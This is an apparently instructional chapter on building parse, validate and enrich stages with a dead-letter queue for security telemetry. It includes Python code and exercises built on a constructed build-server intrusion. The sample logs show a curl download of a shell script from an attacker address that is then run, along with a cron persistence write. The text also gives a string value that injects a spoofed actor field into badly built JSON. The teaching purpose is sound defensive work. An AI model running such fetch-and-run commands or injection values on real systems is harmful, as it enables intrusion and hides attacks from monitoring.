## Parse, Validate, Enrich

### Advance Organizer

**Goal.** Build the stages that sit between raw telemetry and your detection rules. They set bad records aside where you can see them, and they attach context, such as who owns a machine, before any rule runs.

**Use this procedure** whenever a program feeds records to rules, whether it reads a live stream or an intrusion dump.

**You already have:**

- **From Batch Script to Event Stream (ch07.it01):** a program can handle records one at a time and track its read offset (its position in the input).
- **A Shared Schema for Unlike Records (ch04.it02):** unlike records can be mapped to actor, action, target and time, with a pointer back to the raw record.
- **More Logs, Less Signal (ch06.it07):** extra volume helps only if you can use it.

**Three new terms:**

| Term | Plain meaning |
| --- | --- |
| **Schema validation stage** | A step that checks each record has the fields your rules need, in the expected form |
| **Dead-letter queue (DLQ)** | A separate place where failed records are kept with the reason they failed |
| **Enrichment lookup** | Using a field in the record as a join key into a reference table, then attaching what you find |

#### Start with the raw records

These constructed examples come from one intrusion on a build server.

```text
# Linux audit: two records that share serial 812
type=SYSCALL msg=audit(1798164664.000:812): ppid=4398 pid=4401 uid=33 comm="curl" exe="/usr/bin/curl"
type=EXECVE  msg=audit(1798164664.000:812): argc=3 a0="curl" a1="-s" a2="http://203.0.113.50/u.sh"

# Network flow
{"start":"2026-12-25T02:11:09Z","src":"10.20.4.17","dst":"203.0.113.50","dport":443,"bytes_out":1840}

# Cloud API audit log
{"eventTime":"2026-12-25T02:12:30Z","eventName":"AssumeRole","sourceIPAddress":"198.51.100.23"}
```

A collector maps each source into one JSON line in the common schema. Mapping can fail, and the attacker chooses some of the bytes being mapped, such as command arguments.

> [!question] Entry Prediction  
> These five lines reach a script. It has two rules: **A**, the user `www-data` starts a shell; **B**, something writes a file under `/etc/cron.d/`.
>
> 
>
```text
0 {"time":"2026-12-25T02:11:04Z","actor":"www-data","action":"process_exec","target":"/usr/bin/curl","src_ip":"10.20.4.17"}
1 {"time":"2026-12-25T02:11:06Z","actor":"www-data","action":"process_exec","target":"/bin/sh","src_ip":"10.20.4.17","argv":"sh -c "/tmp/u.sh""}
2 {"time":"2026-12-25T02:11:09Z","actor":"www-data","action":"net_connect","target":"203.0.113.50:443","source_ip":"10.20.4.17"}
3 {"time":"Dec 25 10:11:12","actor":"www-data","action":"file_write","target":"/etc/cron.d/sysupd","src_ip":"10.20.4.17"}
4 {"time":"2026-12-25T02:12:30Z","actor":"ci-deploy","action":"AssumeRole","target":"role/deploy","src_ip":"198.51.100.23"}
```
>
> The script reads `time` and `src_ip` inside a `try` block, and on any error it runs `continue` (skip to the next line). How many alerts appear, and what can you conclude about the host?

> [!check]- Answer & Why  
> **Zero alerts, and you can conclude nothing.** Only lines 0 and 4 reach the rules.
>
> - Line 1 is broken JSON because of unescaped quotes. It is the shell that rule A wants.
> - Line 2 names the field `source_ip` instead of `src_ip`.
> - Line 3 has a local time with no year or time zone. It is the persistence write that rule B wants.
>
> The script exits cleanly, so "no alerts" looks like "no attack".

### Conceptual Why + Worked Example

#### Why a failed record must not vanish

The tempting belief is that **a record that fails to parse can be dropped silently**. It is wrong for three reasons:

1. **The failure may be caused by the attacker.** Text they control can break a fragile formatter, so their actions are the ones that disappear.
2. **The failure may be a whole source changing.** One renamed field can remove every record from that source.
3. **You cannot measure what you did not count.** Your rule's replay tests say nothing about records that never reach it.

Real tools make this choice explicit. In Kafka Connect, a tool that moves data between streams and other systems, setting `errors.tolerance = all` skips bad messages, and by default it does not log that they are being dropped. It can instead route them to a dead-letter queue, a separate Kafka topic. [www.confluent.io](https://master.www.confluent.io/blog/kafka-connect-deep-dive-error-handling-dead-letter-queues/)

#### The shape of the pipeline

```mermaid
flowchart LR
    R["Raw line + offset"] --> P{"Parse: readable object?"}
    P -- no --> D[("Dead-letter queue: raw + reason")]
    P -- yes --> V{"Validate: needed fields, right form?"}
    V -- no --> D
    V -- yes --> E{"Enrich: table row at event time?"}
    E -- yes --> F["asset_status = found"]
    E -- no --> U["asset_status = unknown"]
    F --> RU["Detection rules"]
    U --> RU
    D --> C["Count by source and reason, then review"]
```

The two kinds of "no" lead to different places. A record that **fails validation** goes to the DLQ. A valid record with **no table match** continues to the rules, marked `unknown`.

#### Worked example

```python
import json
from datetime import datetime

# Who held each address, and when. An address can move between machines.
ASSETS = {"10.20.4.17": [
    {"from": "2026-12-20T00:00:00Z", "to": "2026-12-24T18:00:00Z",
     "host": "hr-laptop-09", "owner": "hr-team"},
    {"from": "2026-12-24T18:00:00Z", "to": "2026-12-27T00:00:00Z",
     "host": "ci-runner-02", "owner": "platform-team"},
]}
REQUIRED = ["time", "actor", "action", "target", "src_ip"]  # what the rules and joins need

def to_time(text):                      # accepts only our one UTC form
    return datetime.strptime(text, "%Y-%m-%dT%H:%M:%SZ")

def parse(raw):                         # text -> dictionary, or ValueError
    event = json.loads(raw)
    if not isinstance(event, dict):     # "[1,2]" is valid JSON but not a record
        raise ValueError("not a JSON object")
    return event

def problems(event):                    # schema validation: list every fault
    found = []
    for name in REQUIRED:
        value = event.get(name)
        if not isinstance(value, str) or value == "":
            found.append("missing:" + name)   # also covers empty or non-text
    if not found:
        try:
            to_time(event["time"])
        except ValueError:
            found.append("bad_time")
    return found

def enrich(event):                      # join on address AND event time
    when = to_time(event["time"])
    for row in ASSETS.get(event["src_ip"], []):
        if to_time(row["from"]) <= when < to_time(row["to"]):
            return {**event, "asset_status": "found",     # add fields,
                    "asset_host": row["host"],            # never overwrite
                    "asset_owner": row["owner"]}          # the originals
    return {**event, "asset_status": "unknown"}           # keep it, say so

def run(lines, source, received):
    passed, dead = [], []
    for offset, raw in enumerate(lines):
        note = {"source": source, "offset": offset,   # pointer to the record
                "received": received, "raw": raw}     # untouched original
        try:
            event = parse(raw)
        except ValueError:
            dead.append({**note, "stage": "parse", "reason": "not_json"})
            continue                    # skips the rules, but is NOT lost
        bad = problems(event)
        if bad:
            dead.append({**note, "stage": "validate", "reason": ",".join(bad)})
            continue
        passed.append(enrich({**event, "source": source, "offset": offset}))
    assert len(lines) == len(passed) + len(dead)      # every line accounted for
    return passed, dead
```

The dead record stores `received`, the ingestion time, because its event time may be unreadable.

#### Trace of the five lines

I ran this logic on Python 3.12.3:

| Offset | Outcome | Reason or context |
| --- | --- | --- |
| 0 | passed | found: `ci-runner-02` |
| 1 | DLQ, parse | `not_json` |
| 2 | DLQ, validate | `missing:src_ip` |
| 3 | DLQ, validate | `bad_time` |
| 4 | passed | `unknown` |

The accounting identity holds:

$$
\text{read} = \text{passed} + \text{dead-lettered} \quad\Rightarrow\quad 5 = 2 + 3
$$

**Rules A and B still do not fire.** A DLQ does not repair detection. It turns an invisible blind spot into three records you can act on:

- **For the investigation now:** read the raw text. Lines 1 and 3 go on your timeline with their source and offset, graded as evidence from records that failed checks.
- **For the pipeline:** make the collector escape quotes, emit UTC and use `src_ip`. Then run the saved raw records through again. Where the collector cannot regenerate a record, a reviewed repair step may be needed. Do not guess a missing time zone.

Line 4 matters too. Its address is not in the asset table. If temporary credentials from this server were used off the instance, an unknown address is what you would expect, so dropping unmatched records would discard that lead. Line 4 alone does not show that this happened.

### Faded Example

DNS egress records use the same schema, with the queried name in `target`.

| Offset | `time` | `src_ip` | `target` |
| --- | --- | --- | --- |
| 0 | `2026-12-24T09:15:00Z` | `10.20.4.17` | `updates.example.com` |
| 1 | `2026-12-25T02:13:00Z` | `10.20.4.17` | `aGVsbG8.t.example.net` |
| 2 | `2026-12-25T02:13:05Z` | `10.20.4.99` | `x.example.net` |
| 3 | `2026-12-25T02:13:09Z` | `10.20.4.17` | (empty string) |

> [!question] Fill the three blanks, then route the four records
>
> 
>
```python
note = ________A________          # what must a dead record keep?
try:
    event = parse(raw)
except ValueError:
    dead.append({**note, "stage": "parse", "reason": "not_json"})
    continue

# inside enrich():
for row in ASSETS.get(event["src_ip"], []):
    if ________B________:         # which row applies?
        return {**event, "asset_status": "found", "asset_host": row["host"]}
return ________C________          # no row applied
```
>
> Which records pass, with which host? Which go to the DLQ, and why?

> [!check]- Answer & Why  
> **A:** `{"source": source, "offset": offset, "received": received, "raw": raw}`. Source and offset let you find the record again. Raw text lets you re-read it after the parser is fixed.
>
> **B:** `to_time(row["from"]) <= when < to_time(row["to"])`. The address alone matches two machines. Including the start and excluding the end means a handover instant matches only one.
>
> **C:** `{**event, "asset_status": "unknown"}`. A missing table row is a fact about your inventory. The event is still evidence.
>
| Offset | Result |
| --- | --- |
| 0 | passed, `hr-laptop-09` (before the handover) |
| 1 | passed, `ci-runner-02` |
| 2 | passed, `unknown` |
| 3 | DLQ, validate, `missing:target` |
>
> Check: $4 = 3 + 1$.

### Boundary Conditions & Failure Modes

#### 1. Valid form, false content

Validation checks the form of a record, not its truth. Suppose a collector builds JSON by gluing strings together, and the attacker's argument is `ls","actor":"backup","x":"`. The result parses and contains two `actor` fields. Python's parser keeps only the last value for a repeated name, so the actor becomes `backup` and an exclusion for backup jobs could hide the event. [docs.python.org](https://docs.python.org/3/library/json.html?highlight=dumps)

The fix is to have the collector use a real JSON writer, and to reject repeats in the parser:

```python
def no_repeats(pairs):
    out = {}
    for key, value in pairs:
        if key in out:
            raise ValueError("repeated name: " + key)
        out[key] = value
    return out

event = json.loads(raw, object_pairs_hook=no_repeats)
```

#### 2. A record that crashes the stage

In my test on Python 3.12.3, very deeply nested JSON raised `RecursionError`, which `except ValueError` does not catch. One record could stop the whole stage. Limit record size, and send that error to the DLQ as well.

Bytes that are not valid text raise a `ValueError` subclass, so they are caught. Encode those raw bytes (for example, as base64) before writing them as JSON.

#### 3. A validator that is too strict

Require only what your rules and joins depend on, and let extra fields through. Check real source behaviour before tightening a rule. CloudTrail's `sourceIPAddress` is not always an IP address: for AWS services, only the DNS name is shown. A check demanding a numeric address would dead-letter legitimate records. [aws.amazon.com](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/cloudtrail-event-reference-record-contents.html)

#### 4. Enrichment that misleads

- **Stale or wrong table:** joining on the current owner, instead of the owner at event time, blames the wrong machine.
- **`unknown` forgotten by a rule:** a rule that selects only `asset_owner == "platform-team"` never sees unknown assets. Decide what each rule does with them.
- **Blocklist tags:** looking up a destination in a list of bad addresses adds a useful label. It is still blocklist matching, and indicators rotate, so keep your behavioral conditions.

#### 5. A DLQ that becomes a second silent drop

- **Nobody reads it.** Count by source and reason every day, and investigate changes from the usual level.
- **It expires.** In Amazon SQS standard queues, expiry is counted from when the message first entered the original queue, so AWS advises giving the DLQ a longer retention period than the source queue. [aws.amazon.com](https://docs.aws.amazon.com/AWSSimpleQueueService/latest/SQSDeveloperGuide/setting-up-dead-letter-queue-retention.html)
- **It holds sensitive text.** Raw command lines can contain passwords, so restrict who can read it.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem 1: reconcile one day of counts
>
| Source | Read | Passed | DLQ | Notes on failures |
| --- | --- | --- | --- | --- |
| process | 40,000 | 39,800 | 200 | all `not_json`, one host, within 4 minutes |
| flow | 90,000 | 63,000 | 27,000 | all `missing:src_ip`, began at a collector update |
| cloud | 12,000 | 11,100 | 60 | mixed |
>
> a) Which source is losing records silently, and what percentage?  
> b) What do you do about each of the other two?  
> c) A flow rule has 0.9 recall in replay tests. Assume attack records fail at the same rate as all flow records. What recall do you get on the real stream?  
> d) Process records pass 99.5% of the time. Why might recall for this attack still be 0?

> [!check]- Answer & Why  
> **a)** Cloud. $12{,}000 - 11{,}100 - 60 = 840$ records are unaccounted for, which is $840 / 12{,}000 = 7\%$. Find the code path that discards them, fix it and reprocess from the source. More ingestion would not help.
>
> **b)** Flow: 30% fail for one reason starting at one change, which points to schema drift. Map the new field name, add a test with the new form, and reprocess the DLQ. Process: only 0.5%, but concentrated on one host in a short burst. Read those raw records as possible attacker activity before treating them as a formatting bug.
>
> **c)** Flow survival is $63{,}000 / 90{,}000 = 0.7$, so
>
> $$
> \text{recall on the stream} = 0.7 \times 0.9 = 0.63
> $$
>
> **d)** The multiplication in (c) relies on an independence assumption. If the attacker's own input is what breaks the records, all of *their* records can fail while the overall pass rate stays high.

> [!question] Problem 2 (transfer): the VPN alert  
> A VPN hands address `10.50.0.8` to `finance-lt-14` from 00:00 to 02:00 UTC, then to `sales-lt-31` from 02:00 to 06:00.
>
> A DNS tunneling alert covers events at 01:40 UTC. The pipeline processed them at 03:00 and labelled them `sales-lt-31`. A teammate says, "Power off `sales-lt-31` now."
>
> A related endpoint record with time `2026-12-25T09:40:00+08:00` is also in the DLQ as `bad_time`.
>
> What is wrong, what do you fix, and what do you tell your teammate?

> [!check]- Answer & Why  
> **Wrong machine.** The lookup used the processing time. At the event time, 01:40, `finance-lt-14` held the address. Join on event time and keep the validity period of each table row.
>
> **The dead record is the same instant**, since 09:40 at UTC+8 is 01:40 UTC. Its offset is written in the record, so converting it is not a guess. Add that conversion to timestamp normalization, before validation, and keep the raw text. Then reprocess it.
>
> **For your teammate:** do nothing to `sales-lt-31` on this evidence. For `finance-lt-14`, powering off is not the automatic first move, because it destroys what is in memory, including running processes. Cutting its network access while leaving it running can stop the traffic and keep that evidence, although the attacker may notice.

### Retention Anchors

**Decision triggers**

- A record cannot be read or lacks a needed field: send it to the DLQ with raw text, reason and pointer.
- A valid record has no table match: pass it on, marked `unknown`.
- A source's DLQ count changes sharply: suspect schema drift or hostile input, and read samples.
- An enriched name is about to drive an action on a machine: check it against the event time.

**Invariants**

- $\text{read} = \text{passed} + \text{dead-lettered}$, checked for every source.
- Raw input is preserved unchanged.
- Enrichment adds fields and never overwrites the originals.

**Error traps**

- `except: continue` makes a blind spot look like a quiet day.
- A record can pass validation and still be false.
- A high overall pass rate can hide the loss of every record that matters.
- A full DLQ that nobody reviews detects nothing.
